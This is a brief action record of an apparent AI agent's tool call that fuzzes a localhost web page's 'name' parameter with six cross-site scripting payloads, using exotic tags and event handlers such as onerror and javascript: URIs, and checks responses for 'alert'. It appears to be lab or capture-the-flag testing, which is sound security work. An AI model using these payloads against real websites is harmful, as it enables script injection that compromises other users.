# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"alert","max-requests":6,"query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32816/page","variables":{"payload":["\u003cobject data=javascript:alert('XSS')\u003e","\u003cembed src=javascript:alert('XSS')\u003e","\u003cvideo\u003e\u003csource onerror=alert('XSS')\u003e","\u003caudio src=x onerror=alert('XSS')\u003e","\u003cxss onclick=alert('XSS')\u003eclick","\u003cisindex type=image src=1 onerror=alert('XSS')\u003e"]}},"identifier":"xss_exotic_tags"}
```

